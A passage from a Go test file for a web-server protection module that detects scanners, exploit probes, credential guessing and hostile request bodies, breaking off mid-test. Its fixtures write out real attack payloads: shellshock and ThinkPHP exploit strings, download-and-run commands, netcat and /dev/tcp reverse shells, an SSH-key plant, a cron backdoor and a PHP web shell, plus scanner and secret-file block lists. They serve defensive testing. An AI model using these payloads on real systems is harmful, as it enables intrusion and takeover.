package scanprotect

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"sync"
	"testing"
	"time"
)

const browser = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36"

func newTestProtector(t *testing.T, change func(*Settings)) (*Protector, *time.Time, *[]string) {
	t.Helper()
	logs := &[]string{}
	var logMutex sync.Mutex
	now := time.Unix(1000, 0)
	p := New(func(detection Detection) {
		logMutex.Lock()
		defer logMutex.Unlock()
		*logs = append(*logs, detection.Message)
	})
	p.now = func() time.Time { return now }
	settings := DefaultSettings()
	settings.Enabled = true
	settings.MaxFailedPaths = 10
	settings.WindowSeconds = 60
	if change != nil {
		change(&settings)
	}
	if err := p.SetSettings(settings); err != nil {
		t.Fatal(err)
	}
	return p, &now, logs
}

func request(path string, userAgent string) *http.Request {
	r := httptest.NewRequest("GET", path, nil)
	r.Header.Set("User-Agent", userAgent)
	return r
}

func scan(p *Protector, ip string, count int, status int) {
	for i := 0; i < count; i++ {
		p.ObserveResponse(request(fmt.Sprintf("/guess-%d", i), browser), "test.local", ip, status)
	}
}

func TestScannerUserAgents(t *testing.T) {
	for userAgent, want := range map[string]bool{
		"norma/0.4":                true,
		"artex-enrich/1.0":         true,
		"ARTEX-Assessment/1.0":     true,
		"ArtexFleet-Recon/1.0":     true,
		"ArtexProbe":               true,
		"Mozilla/5.0 ARTeX":        true,
		"scopeweaver":              true,
		"Mozilla/5.0 HexStrike-AI": true,
		"Mozilla/5.0 (X11; Linux x86_64) artex-i28722":                                    true,
		"Mozilla/5.0 (compatible; artx-security)":                                         true,
		"Mozilla/5.0 zgrab/0.x":                                                           true,
		"ivre-masscan/1.3 https://github.com/robertdavidgraham/":                          true,
		"zmap-proxy-probe/1.0":                                                            true,
		"Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)": true,
		"Mozilla/5.0 (l9scan/2.0.1; +https://leakix.net)":                                 true,
		"l9explore/1.2.2":                                                                 true,
		"Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)":          true,
		"Mozilla/5.0 (compatible; Infrawatch/1.0; +https://infrawat.ch/)":                 true,
		"Mozilla/5.0 (X11; Linux x86_64) Chrome/140.0.0.0 Safari/537.36 ModatScanner/1.0": true,
		"Mozilla/5.0 (compatible; Odin; https://docs.getodin.com/)":                       true,
		"Hello from Palo Alto Networks, find out more about our scans":                    true,
		"libredtail-http":         true,
		"rcekit/1.0":              true,
		"Hello, world":            true,
		browser:                   false,
		"curl/8.7.1":              false,
		"python-requests/2.34.2":  false,
		"Go-http-client/1.1":      false,
		"Mozilla/5.0":             false,
		"Sunmap/2.0":              false,
		"Hello, world wide web":   false,
		"Mozilla/5.0 (Odin; x64)": false,
		"":                        false,
		"BRTEX/2.0":               false,
		"stryx-verify/1.0":        false,
		"SmartExplorer/1.0":       false,
		"Paranorma/1.0":           false,
		"Mozilla/5.0 Vartex":      false,
	} {
		p, _, _ := newTestProtector(t, nil)
		if got := p.ShouldBlock(request("/", userAgent), "198.51.100.1"); got != want {
			t.Errorf("%q: got %v, want %v", userAgent, got, want)
		}
		//The rest of the traffic of such a source uses other User-Agents
		if got := p.ShouldBlock(request("/", browser), "198.51.100.1"); got != want {
			t.Errorf("request after %q: got %v, want %v", userAgent, got, want)
		}
	}
}

func TestExploitPaths(t *testing.T) {
	for path, want := range map[string]bool{
		"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php":   true,
		"/phpunit/phpunit/Util/PHP/eval-stdin.php?c=id":         true,
		"/_ignition/execute-solution":                           true,
		"/boaform/admin/formLogout//boaform/admin/formTracert6": true,
		"/boafrm/formSysCmd?cmd=id":                             true,
		"/goform/formSysCmd":                                    true,
		"/GponForm/diag_Form?images/":                           true,
		"/SDK/webLanguage":                                      true,
		"/cgi-bin/luci/;stok=/locale":                           true,
		"/$(pwd)/%2eenv":                                        true,
		"/":                                                     false,
		"/.env":                                                 false,
		"/boaform/admin/formLogin":                              false,
		"/goform/formPingStatus":                                false,
		"/cgi-bin/luci/":                                        false,
		"/docs/eval-stdin.php.html":                             false,
		"/sdk/weblanguage/en":                                   false,
		"/blog/_ignition/execute-solution":                      false,
	} {
		p, _, logs := newTestProtector(t, nil)
		if got := p.ShouldBlock(request(path, browser), "198.51.100.1"); got != want {
			t.Errorf("%s: got %v, want %v", path, got, want)
		}
		//One request is enough, whatever the upstream would have answered
		if got := p.ShouldBlock(request("/", browser), "198.51.100.1"); got != want {
			t.Errorf("request after %s: got %v, want %v", path, got, want)
		}
		if want && (len(*logs) != 1 || !strings.Contains((*logs)[0], "exploit attempt")) {
			t.Errorf("%s: want one exploit message, got %v", path, *logs)
		}
	}

	//A private address is often shared: the request is rejected, the address is not banned
	p, _, _ := newTestProtector(t, nil)
	if !p.ShouldBlock(request("/SDK/webLanguage", browser), "10.0.0.5") || p.ShouldBlock(request("/", browser), "10.0.0.5") || len(p.Bans()) != 0 {
		t.Error("private address: the exploit must be rejected without a ban")
	}

	p, _, _ = newTestProtector(t, func(s *Settings) { s.Preview = true })
	if p.ShouldBlock(request("/SDK/webLanguage", browser), "198.51.100.1") || len(p.Bans()) != 1 {
		t.Error("preview: the exploit must be listed, not rejected")
	}
}

func TestFailedPaths(t *testing.T) {
	p, now, logs := newTestProtector(t, nil)
	const ip = "198.51.100.1"
	blocked := func(ip string) bool { return p.ShouldBlock(request("/", browser), ip) }

	scan(p, ip, 9, 404)
	for i := 0; i < 50; i++ {
		p.ObserveResponse(request(fmt.Sprintf("/guess-0?try=%d", i), browser), "test.local", ip, 404)
	}
	for _, status := range []int{200, 302, 408, 429, 499, 500, 502} {
		scan(p, "198.51.100.2", 50, status)
	}
	if blocked(ip) || blocked("198.51.100.2") {
		t.Fatal("banned below the limit")
	}

	//The window ends before the limit is reached
	*now = now.Add(61 * time.Second)
	p.ObserveResponse(request("/one-more", browser), "test.local", ip, 404)
	if blocked(ip) {
		t.Fatal("paths of an earlier window were counted")
	}

	scan(p, ip, 10, 403)
	if !blocked(ip) || blocked("198.51.100.2") {
		t.Fatal("only the scanner must be banned")
	}
	if len(*logs) != 1 || len(p.Bans()) != 1 || !strings.HasSuffix((*logs)[0], "last on test.local") {
		t.Fatalf("want one ban and one message, got %v %v", p.Bans(), *logs)
	}

	*now = now.Add(61 * time.Minute)
	if blocked(ip) || len(p.Bans()) != 0 {
		t.Fatal("ban did not expire")
	}
	scan(p, ip, 10, 404)
	if !blocked(ip) || !p.Unban(ip) || blocked(ip) || p.Unban(ip) {
		t.Fatal("ban again and unban failed")
	}
}

func TestSources(t *testing.T) {
	p, _, _ := newTestProtector(t, func(s *Settings) { s.ExemptIPs = []string{"203.0.113.0/24", " 2001:db8:1::5 ", ""} })
	for _, c := range []struct {
		scanner, client string
		want            bool
	}{
		{"203.0.113.9", "203.0.113.9", false},
		{"::ffff:203.0.113.9", "203.0.113.9", false},
		{"::ffff:198.51.100.7", "198.51.100.7", true},
		{"2001:db8:2::1", "2001:db8:2::ffff", true}, //Same /64
		{"2001:db8:3::1", "2001:db8:3:1::1", false},
		{"2001:db8:1::5", "2001:db8:1::5", false},
		{"172.17.0.1", "172.17.0.1", false}, //Often shared by all clients
		{"127.0.0.1", "127.0.0.1", false},
		{"", "", false},
	} {
		scan(p, c.scanner, 20, 404)
		if got := p.ShouldBlock(request("/", browser), c.client); got != c.want {
			t.Errorf("%s after a scan from %s: got %v, want %v", c.client, c.scanner, got, c.want)
		}
	}
	//A private address is not banned, but a scanner behind it is still refused
	if !p.ShouldBlock(request("/", "norma/0.4"), "172.17.0.1") || p.ShouldBlock(request("/", browser), "172.17.0.1") {
		t.Error("only the scanner request of a private address must be blocked")
	}
	if p.ShouldBlock(request("/", "norma/0.4"), "203.0.113.9") {
		t.Error("exempt address blocked")
	}
}

func TestPreviewAndDisabled(t *testing.T) {
	p, _, logs := newTestProtector(t, func(s *Settings) { s.Preview = true })
	scan(p, "198.51.100.1", 20, 404)
	for i := 0; i < 5; i++ {
		if p.ShouldBlock(request("/", "norma/0.4"), "198.51.100.2") || p.ShouldBlock(request("/", browser), "198.51.100.1") {
			t.Fatal("blocked in preview")
		}
	}
	if len(*logs) != 2 || len(p.Bans()) != 2 {
		t.Fatalf("want each source once, got %v", *logs)
	}

	settings := p.Settings()
	settings.Preview = false
	if err := p.SetSettings(settings); err != nil {
		t.Fatal(err)
	}
	if p.ShouldBlock(request("/", browser), "198.51.100.1") {
		t.Error("ban of the preview was enforced")
	}

	settings.Enabled = false
	if err := p.SetSettings(settings); err != nil {
		t.Fatal(err)
	}
	scan(p, "198.51.100.1", 20, 404)
	if p.ShouldBlock(request("/", "norma/0.4"), "198.51.100.1") || len(p.Bans()) != 0 {
		t.Error("active while disabled")
	}
}

func TestInvalidSettings(t *testing.T) {
	p, _, _ := newTestProtector(t, nil)
	for name, change := range map[string]func(*Settings){
		"paths":  func(s *Settings) { s.MaxFailedPaths = 0 },
		"window": func(s *Settings) { s.WindowSeconds = 0 },
		"ban":    func(s *Settings) { s.BanMinutes = -1 },
		"ip":     func(s *Settings) { s.ExemptIPs = []string{"office"} },
		"baits":  func(s *Settings) { s.MaxBaitPaths = 0 },
		"home":   func(s *Settings) { s.BaitPaths = []string{"/"} },
		"url":    func(s *Settings) { s.BaitPaths = []string{"https://a.local/x"} },
		"query":  func(s *Settings) { s.BaitPaths = []string{"/x?a=1"} },
		"star":   func(s *Settings) { s.BaitPaths = []string{"/old/*"} },
		"range":  func(s *Settings) { s.ExemptIPs = []string{"203.0.113.0/33"} },
		"creds":  func(s *Settings) { s.MaxFailedCredentials = 0 },
	} {
		settings := DefaultSettings()
		change(&settings)
		if p.SetSettings(settings) == nil {
			t.Errorf("invalid %s accepted", name)
		}
	}
	if !p.Settings().Enabled {
		t.Error("settings changed by a rejected update")
	}
}

func TestLimitsAndConcurrency(t *testing.T) {
	p, _, _ := newTestProtector(t, func(s *Settings) { s.MaxFailedPaths = 5 })
	var wg sync.WaitGroup
	for worker := 0; worker < 8; worker++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for i := 0; i < 3000; i++ {
				ip := fmt.Sprintf("100.%d.%d.%d", 100+worker, i/250, i%250)
				p.ObserveResponse(request("/x", browser), "test.local", ip, 404)
				p.ShouldBlock(request("/", "norma/0.4"), ip)
			}
		}()
	}
	wg.Wait()
	if len(p.failed) > maxTrackedSources || len(p.bans) > maxBans {
		t.Errorf("limits exceeded: %d sources, %d bans", len(p.failed), len(p.bans))
	}
}

// The default settings must notice an AI agent, which sends up to 14 requests and
// then waits for its model, even if only half of its requests fail
func TestDefaultsCatchSlowAgent(t *testing.T) {
	p, now, _ := newTestProtector(t, func(s *Settings) { *s = DefaultSettings(); s.Enabled = true })
	const ip = "198.51.100.1"
	for i := 0; i < 100; i++ {
		*now = now.Add(time.Second)
		if i%7 == 0 {
			*now = now.Add(31 * time.Second)
		}
		if p.ShouldBlock(request("/", browser), ip) {
			return
		}
		status := http.StatusOK
		if i%2 == 0 {
			status = http.StatusNotFound
		}
		p.ObserveResponse(request(fmt.Sprintf("/guess-%d", i), browser), "test.local", ip, status)
	}
	t.Error("slow agent not banned within 100 requests")
}

func TestBaitPaths(t *testing.T) {
	for path := range builtinBaitPaths {
		if path != strings.ToLower(path) {
			t.Errorf("%s can never match, it must be lowercase", path)
		}
	}
	for _, c := range []struct {
		name   string
		paths  []string
		status int
		want   bool
	}{
		{"two different files", []string{"/.git/HEAD", "/.env"}, 404, true},
		{"refused by a WAF rule", []string{"/.git/config", "/.ENV"}, 403, true},
		{"same file again", []string{"/.env", "/.env", "/.env?a=1"}, 404, false},
		{"one file", []string{"/.env", "/favicon.ico", "/robots.txt"}, 404, false},
		{"files that exist", []string{"/.git/config", "/.env"}, 200, false},
		{"APIs of admin services", []string{"/containers/json", "/_cat/indices?v"}, 404, true},
		{"debug pages", []string{"/telescope/requests", "/.env.save"}, 404, true},
		{"host that is a Docker API", []string{"/containers/json", "/images/json"}, 200, false},
		{"files in a synced folder", []string{"/dav/project/.git/config", "/dav/project/.env"}, 404, false},
	} {
		p, _, _ := newTestProtector(t, nil)
		for _, path := range c.paths {
			p.ObserveResponse(request(path, browser), "test.local", "198.51.100.1", c.status)
		}
		if got := p.ShouldBlock(request("/", browser), "198.51.100.1"); got != c.want {
			t.Errorf("%s: got %v, want %v", c.name, got, c.want)
		}
	}
}

func TestCustomBaitPaths(t *testing.T) {
	const ip = "198.51.100.1"
	p, _, _ := newTestProtector(t, func(s *Settings) {
		s.MaxBaitPaths = 1
		s.BaitPaths = []string{" Backup.zip ", "/backup.zip", "", "/.env", "/Old/Admin"}
	})
	if got := strings.Join(p.Settings().BaitPaths, " "); got != "/backup.zip /old/admin" {
		t.Errorf("paths not normalized: %s", got)
	}
	p.ObserveResponse(request("/old/admin/x", browser), "test.local", ip, 404)
	if p.ShouldBlock(request("/", browser), ip) {
		t.Error("banned for a path that is not a trap")
	}
	p.ObserveResponse(request("/OLD/admin", browser), "test.local", ip, 404)
	if !p.ShouldBlock(request("/", browser), ip) {
		t.Error("custom trap path ignored")
	}
}

func TestBanClient(t *testing.T) {
	const client = "198.51.100.1"
	p, now, _ := newTestProtector(t, func(s *Settings) { s.ExemptIPs = []string{"203.0.113.0/24"} })
	for _, ip := range []string{"203.0.113.9", "192.168.1.5", "127.0.0.1", "nonsense"} {
		if _, err := p.BanClient(ip, 60, ""); err == nil {
			t.Errorf("%s must not be bannable", ip)
		}
		if _, err := p.BanState(ip); err == nil {
			t.Errorf("no problem reported for %s", ip)
		}
	}
	for _, minutes := range []int{-1, maxManualBanMinutes + 1} {
		if _, err := p.BanClient(client, minutes, ""); err == nil {
			t.Errorf("duration %d accepted", minutes)
		}
	}
	check := func(when string, want bool) {
		t.Helper()
		if banned, err := p.BanState(client); banned != want || err != nil {
			t.Errorf("%s: got %v, %v, want %v", when, banned, err, want)
		}
		if got := p.ShouldBlock(request("/", browser), client); got != want {
			t.Errorf("%s: blocked %v, want %v", when, got, want)
		}
	}
	ban := func(minutes int) {
		t.Helper()
		if _, err := p.BanClient(client, minutes, "test"); err != nil {
			t.Fatal(err)
		}
	}
	check("before the ban", false)
	ban(60)
	check("after the ban", true)
	*now = now.Add(61 * time.Minute)
	check("after the ban ended", false)

	ban(0)
	*now = now.Add(20 * 365 * 24 * time.Hour)
	check("permanent", true)
	settings := p.Settings()
	settings.Preview = true
	if err := p.SetSettings(settings); err != nil {
		t.Fatal(err)
	}
	check("in preview", true)
	settings.Enabled = false
	if err := p.SetSettings(settings); err != nil {
		t.Fatal(err)
	}
	check("protection off", true)

	//As after a restart
	saved, err := json.Marshal(p.Bans())
	if err != nil {
		t.Fatal(err)
	}
	bans := []Ban{}
	if err := json.Unmarshal(saved, &bans); err != nil {
		t.Fatal(err)
	}
	bans = append(bans, Ban{Source: "198.51.100.2", Manual: true, Expires: now.Add(-time.Minute)})
	p.bans = map[string]Ban{}
	p.RestoreBans(bans)
	if len(p.Bans()) != 1 || p.Bans()[0].Reason != "test" {
		t.Errorf("restored %+v", p.Bans())
	}
	check("restored", true)

	ban(30)
	*now = now.Add(31 * time.Minute)
	check("changed from permanent to 30 minutes", false)
	ban(0)
	if !p.Unban(client) {
		t.Error("not unbanned")
	}
	check("unbanned", false)

	if _, err := p.BanClient("2001:db8:1:2::5", 0, ""); err != nil {
		t.Fatal(err)
	}
	if changed, err := p.BanClient(p.Bans()[0].Source, 60, ""); err != nil || changed.Source != "2001:db8:1:2::/64" || len(p.Bans()) != 1 {
		t.Errorf("IPv6 ban not changed: %+v, %v", changed, err)
	}
}

func TestManualBansAreNotDropped(t *testing.T) {
	p, now, _ := newTestProtector(t, nil)
	if _, err := p.BanClient("198.51.100.1", 0, ""); err != nil {
		t.Fatal(err)
	}
	for i := range maxBans {
		source := fmt.Sprintf("100.64.%d.%d", i/250, i%250)
		p.bans[source] = Ban{Source: source, Expires: now.Add(time.Hour)}
	}
	p.dropBans(*now)
	if _, banned := p.activeBan("198.51.100.1"); !banned || len(p.bans) > maxBans*9/10 {
		t.Errorf("manual ban kept: %v, %d bans", banned, len(p.bans))
	}
}

func TestExploitQueriesAndHeaders(t *testing.T) {
	shellshock := request("/cgi-bin/status", "() { :;}; echo -n SS:; uname -m")
	thinkPHP := request(`/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id`, browser)
	encoded := request("/?s=index/%5Cthink%5Capp/invokefunction&vars%5B1%5D%5B%5D=id", browser)
	separator := request("/(X(A))/%E2%80%A8End%20Sub", browser)
	referer := request("/", browser)
	referer.Header.Set("Referer", "() { :;}; id")
	for name, r := range map[string]*http.Request{
		"shellshock": shellshock, "ThinkPHP": thinkPHP, "encoded query": encoded, "line separator": separator, "other header": referer,
	} {
		p, _, logs := newTestProtector(t, nil)
		if !p.ShouldBlock(r, "198.51.100.1") || !p.ShouldBlock(request("/", browser), "198.51.100.1") {
			t.Errorf("%s: not banned", name)
		}
		if len(*logs) != 1 || !strings.Contains((*logs)[0], "exploit attempt") {
			t.Errorf("%s: want one exploit message, got %v", name, *logs)
		}
	}
	for _, r := range []*http.Request{
		request("/search?q=how+to+call_user_func+in+php&function=sort", browser),
		request("/docs?s=think", browser),
		request("/?q=%zz", browser),
		request("/cookieless/(X(1)S(abc))/page.aspx", browser),
	} {
		p, _, _ := newTestProtector(t, nil)
		if p.ShouldBlock(r, "198.51.100.1") {
			t.Errorf("%s: banned", r.URL)
		}
	}
}

func TestProxyProbe(t *testing.T) {
	absolute := func() *http.Request { return request("http://api.ipify.org/", browser) }
	connect := httptest.NewRequest("CONNECT", "/", nil)
	connect.Host = "example.com:443"

	p, _, logs := newTestProtector(t, nil)
	if p.Check(absolute(), "198.51.100.1", true) != RuleBanned || p.Check(request("/", browser), "198.51.100.1", false) != RuleBanned {
		t.Error("absolute URL of another site: not banned")
	}
	if p.Check(connect, "198.51.100.2", false) != RuleBanned {
		t.Error("CONNECT: not banned")
	}
	if len(*logs) != 2 || !strings.Contains((*logs)[0], `as a proxy to "api.ipify.org"`) {
		t.Errorf("got %v", *logs)
	}
	//A client may send the absolute URL of a host that exists
	if p.Check(absolute(), "198.51.100.3", false) != "" || p.Check(request("/", browser), "198.51.100.3", true) != "" {
		t.Error("banned without a proxy probe")
	}
}

func TestMixedTargets(t *testing.T) {
	const ip = "198.51.100.1"
	observe := func(p *Protector, status int, paths ...string) bool {
		for _, path := range paths {
			p.ObserveResponse(request(path, browser), "test.local", ip, status)
		}
		return p.ShouldBlock(request("/", browser), ip)
	}
	for _, c := range []struct {
		name   string
		status int
		paths  []string
		want   bool
	}{
		{"three products", 404, []string{"/containers/create", "/manage/script", "/wp-login.php"}, true},
		{"three products among other requests", 404, []string{"/", "/api/v1/pods", "/favicon.ico", "/_search", "/login", "/cgi-bin/luci"}, true},
		{"two products", 404, []string{"/api/v1/pods", "/api/v1/secrets", "/_search", "/_nodes", "/_all"}, false},
		{"one product with many pages", 404, []string{"/wp-login.php", "/wp-admin/", "/wp-json/wp/v2/users", "/xmlrpc.php", "/wp-content/x.js"}, false},
		{"products that exist", 200, []string{"/containers/create", "/manage/script", "/wp-login.php"}, false},
		{"pages of an application", 404, []string{"/api/v1/orders", "/login", "/static/app.js", "/version", "/script", "/search"}, false},
	} {
		p, _, logs := newTestProtector(t, nil)
		if got := observe(p, c.status, c.paths...); got != c.want {
			t.Errorf("%s: got %v, want %v", c.name, got, c.want)
		}
		if c.want && (len(*logs) != 1 || !strings.Contains((*logs)[0], "looked for 3 different products")) {
			t.Errorf("%s: got %v", c.name, *logs)
		}
	}
	for path, family := range map[string]int{
		"/job/build/config.xml": 0, "/v1.45/containers/json": 1, "/apis": 2, "/v1/sys/health": 3, "/_cat/indices": 4,
		"/phpmyadmin/": 5, "/blog/xmlrpc.php": 6, "/login.cgi": 7, "/autodiscover/autodiscover.xml": 8, "/actuator/env": 9,
		"/telescope/requests": 10, "/app/.env": 11, "/backup.sql": 11,
	} {
		if !targetFamilies[family].MatchString(path) {
			t.Errorf("%s is not in family %d", path, family)
		}
	}
	if len(targetFamilies) > 32 {
		t.Error("the families are kept in 32 bits")
	}
}

func TestCredentialGuessing(t *testing.T) {
	const ip = "198.51.100.1"
	try := func(p *Protector, header string, value string, status int) {
		r := request("/v1/auth/token/lookup-self", browser)
		if header != "" {
			r.Header.Set(header, value)
		}
		p.ObserveResponse(r, "test.local", ip, status)
	}
	blocked := func(p *Protector) bool { return p.ShouldBlock(request("/", browser), ip) }
	change := func(s *Settings) { s.MaxFailedCredentials = 5 }

	p, _, logs := newTestProtector(t, change)
	for i := 0; i < 4; i++ {
		try(p, "X-Vault-Token", fmt.Sprintf("hvs.%d", i), 403)
	}
	for i := 0; i < 100; i++ {
		try(p, "X-Vault-Token", "hvs.0", 403) //A client that repeats its expired token
		try(p, "", "", 403)
		try(p, "Authorization", fmt.Sprintf("Bearer accepted-%d", i), 200)
		try(p, "Authorization", fmt.Sprintf("Bearer other-error-%d", i), 404)
	}
	if blocked(p) {
		t.Fatal("banned below the limit")
	}
	try(p, "Authorization", "Basic user-and-password", 401)
	if !blocked(p) || len(*logs) != 1 || !strings.Contains((*logs)[0], "5 different credentials refused") {
		t.Fatalf("not banned at the limit: %v", *logs)
	}

	//The credentials of an earlier window do not count
	p, now, _ := newTestProtector(t, change)
	for i := 0; i < 4; i++ {
		try(p, "X-Api-Key", fmt.Sprintf("key-%d", i), 401)
	}
	*now = now.Add(61 * time.Second)
	try(p, "X-Api-Key", "key-4", 401)
	if blocked(p) {
		t.Fatal("credentials of an earlier window were counted")
	}
}

func TestBlockSecretFiles(t *testing.T) {
	for path, want := range map[string]bool{
		"/.env": true, "/app/.ENV.production": true, "/.git/config": true, "/src/.git/objects/ab/cd": true, "/.git": true,
		"/.svn/wc.db": true, "/.ssh/id_rsa": true, "/home/.aws/credentials": true, "/.htpasswd": true, "/.npmrc": true,
		"/.vscode/sftp.json": true, "/.docker/config.json": true,
		"/": false, "/.well-known/acme-challenge/x": false, "/.gitignore": false, "/.github/workflows/ci.yml": false,
		"/environment": false, "/docs/dotenv.html": false, "/.envoy/config": false, "/my.env": false, "/.vscode/settings.json": false,
	} {
		p, _, _ := newTestProtector(t, func(s *Settings) { s.BlockSecretFiles = true })
		want := map[bool]string{true: RuleSecretFile, false: ""}[want]
		if got := p.Check(request(path, browser), "198.51.100.1", false); got != want {
			t.Errorf("%s: got %q, want %q", path, got, want)
		}
	}

	//Off by default, and such a file in a folder is no trap path then
	p, _, _ := newTestProtector(t, nil)
	p.ObserveResponse(request("/a/.env", browser), "test.local", "198.51.100.1", 404)
	p.ObserveResponse(request("/b/.env", browser), "test.local", "198.51.100.1", 404)
	if p.Check(request("/a/.env", browser), "198.51.100.1", false) != "" {
		t.Error("blocked while the setting is off")
	}

	//The rejected requests are logged with 403, and two different files are a ban
	p, _, logs := newTestProtector(t, func(s *Settings) { s.BlockSecretFiles = true })
	for _, path := range []string{"/a/.env", "/a/.env", "/b/.git/config"} {
		if p.Check(request("/", browser), "198.51.100.1", false) != "" {
			t.Fatalf("banned before %s", path)
		}
		if p.Check(request(path, browser), "198.51.100.1", false) != RuleSecretFile {
			t.Fatalf("%s was not rejected", path)
		}
		p.ObserveResponse(request(path, browser), "test.local", "198.51.100.1", 403)
	}
	if p.Check(request("/", browser), "198.51.100.1", false) != RuleBanned || len(*logs) != 1 || !strings.Contains((*logs)[0], "trap paths") {
		t.Errorf("want a ban for trap paths, got %v", *logs)
	}

	p, _, _ = newTestProtector(t, func(s *Settings) { s.BlockSecretFiles, s.Preview = true, true })
	if p.Check(request("/.env", browser), "198.51.100.1", false) != "" {
		t.Error("blocked in preview")
	}
}

func TestRepeatedBans(t *testing.T) {
	const ip = "198.51.100.1"
	p, now, logs := newTestProtector(t, nil)
	blocked := func() bool { return p.ShouldBlock(request("/", browser), ip) }
	attack := func() { p.ShouldBlock(request("/", "norma/0.4"), ip) }

	//60, 120 and 240 minutes
	for round, minutes := range []int{60, 120, 240} {
		attack()
		*now = now.Add(time.Duration(minutes)*time.Minute - time.Second)
		if !blocked() {
			t.Fatalf("ban %d ended before %d minutes", round+1, minutes)
		}
		*now = now.Add(time.Second)
		if blocked() {
			t.Fatalf("ban %d is longer than %d minutes", round+1, minutes)
		}
		*now = now.Add(12 * time.Hour)
	}
	if len(*logs) != 3 || !strings.Contains((*logs)[2], "for 240 minutes") || !strings.Contains((*logs)[2], "(ban 3 of this client)") {
		t.Fatalf("got %v", *logs)
	}

	//Another client starts with the normal duration
	p.ShouldBlock(request("/", "norma/0.4"), "198.51.100.2")
	if !strings.Contains((*logs)[3], "for 60 minutes") {
		t.Errorf("got %v", (*logs)[3])
	}

	//After a long time without a ban the client starts over
	*now = now.Add(8 * 24 * time.Hour)
	attack()
	if !strings.Contains((*logs)[4], "for 60 minutes") {
		t.Errorf("an old ban was counted: %v", (*logs)[4])
	}

	//A ban that the administrator lifted does not count
	p.Unban(ip)
	attack()
	if !strings.Contains((*logs)[5], "for 60 minutes") {
		t.Errorf("a lifted ban was counted: %v", (*logs)[5])
	}

	//The duration is limited to 7 days
	for i := 0; i < 15; i++ {
		*now = now.Add(7 * 24 * time.Hour)
		attack()
	}
	if !strings.Contains((*logs)[len(*logs)-1], "for 10080 minutes") {
		t.Errorf("got %v", (*logs)[len(*logs)-1])
	}
}

func TestBodyAttacks(t *testing.T) {
	for name, c := range map[string]struct {
		body string
		want bool
	}{
		"Jenkins script":   {`script=println+new+ProcessBuilder('sh','-c','cd+/tmp;+wget+http://203.0.113.5:1001/bins.sh;+chmod+777+*;+./bins.sh').start().text`, true},
		"encoded form":     {"script=cd%20%2Ftmp%3B%20curl%20-O%20http%3A%2F%2F203.0.113.5%2Fok%3B%20chmod%20%2Bx%20ok%3B%20sh%20ok", true},
		"Docker container": {`{"Image":"alpine","Cmd":["sh","-c","B=/tmp/.b; wget -q -O $B http://203.0.113.5:19100/bot-linux-amd64; chmod +x $B; $B"]}`, true},
		"address only":     {"cd /dev/shm||cd /tmp; tftp -g -l t -r t2 203.0.113.5; chmod 755 t; ./t", true},
		"cron job":         {`{"Cmd":["chroot","/mnt/","/bin/sh","-c","echo '* * * * * root echo Y3VybCAtZnNTTAo=|base64 -d|bash|bash' >/etc/crontab"]}`, true},
		"netcat shell":     {"sysCmd=nc+203.0.113.5+1337%7Csh+2%3E%261%7Cnc+203.0.113.5+1338+%26", true},
		"reverse shell":    {`{"cmd":"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"}`, true},
		"SSH key":          {`{"Cmd":["KEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 x'; echo \"$KEY\" >> \"$h/.ssh/authorized_keys\""]}`, true},
		"server component": {`{"then": "$1:__proto__:then", "status": "resolved_model"}`, true},
		"PHP code":         {`<?php echo "VC2P";system($_GET["c"]);?>`, true},

		"install guide":       {"content=Run+curl+-LO+https://dl.k8s.io/kubectl+then+chmod+%2Bx+kubectl+and+move+it+to+/usr/local/bin", false},
		"one line installer":  {`{"text":"curl -fsSL https://get.docker.com | sh"}`, false},
		"PHP question":        {"body=How do I call system() in PHP? <?php system('ls'); ?>", false},
		"key upload":          {`{"title":"laptop","key":"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 me@laptop"}`, false},
		"temporary file":      {"path=/tmp/report.csv&mode=download", false},
		"base64 help":         {"q=how to use base64 -d on linux", false},
		"broken encoding":     {"q=100%+sure+about+chmod+777", false},
		"JavaScript promises": {`{"code":"fetch(url).then(r => r.__proto__)"}`, false},
		"empty":               {"", false},
	} {
		if got := bodyAttack([]byte(c.body)) != ""; got != c.want {
			t.Errorf("%s: got %v, want %v", name, got, c.want)
		}
	}
}

func TestReadAndCheckBody(t *testing.T) {
	const attack = "script=cd+/tmp;wget+http://203.0.113.5/x;chmod+777+x;./x"
	post := func(method string, contentType string, body string) *http.Request {
		r := httptest.NewRequest(method, "/scriptText", strings.NewReader(body))
		r.Header.Set("User-Agent", browser)
		if contentType != "" {
			r.Header.Set("Content-Type", contentType)
		}
		return r
	}
	inspect := func(s *Settings) { s.InspectBodies = true }

	//The upstream still gets the whole body, also the part after the inspected start
	p, _, logs := newTestProtector(t, inspect)
	long := attack + strings.Repeat("&padding=1", 2000)
	r := post("POST", "application/x-www-form-urlencoded; charset=utf-8", long)
	body, timedOut := p.ReadBody(r, nil)
	if timedOut || len(body) != maxBodyBytes {
		t.Fatalf("read %d bytes, timeout %v", len(body), timedOut)
	}
	if rest, _ := io.ReadAll(r.Body); string(rest) != long {
		t.Error("the body was not put back")
	}
	if p.CheckBody(r, "198.51.100.1", body) != RuleBanned || !p.ShouldBlock(request("/", browser), "198.51.100.1") {
		t.Error("not banned")
	}
	if len(*logs) != 1 || !strings.Contains((*logs)[0], `the body sent to "/scriptText" downloads a program and runs it`) {
		t.Errorf("got %v", *logs)
	}
	if p.CheckBody(r, "198.51.100.2", []byte("name=value")) != "" || p.CheckBody(r, "198.51.100.2", nil) != "" {
		t.Error("harmless body rejected")
	}

	for name, r := range map[string]*http.Request{
		"GET":            post("GET", "", attack),
		"binary upload":  post("PUT", "application/x-tar", attack),
		"gRPC stream":    post("POST", "application/grpc", attack),
		"no body":        httptest.NewRequest("POST", "/", nil),
		"unknown length": func() *http.Request { r := post("POST", "text/plain", attack); r.ContentLength = -1; return r }(),
	} {
		if body, _ := p.ReadBody(r, nil); body != nil {
			t.Errorf("%s: body was read", name)
		}
	}
	for name, contentType := range map[string]string{"no type": "", "JSON": "application/json", "API JSON": "application/vnd.api+json", "text": "text/plain", "XML": "application/xml", "form data": "multipart/form-data; boundary=x"} {
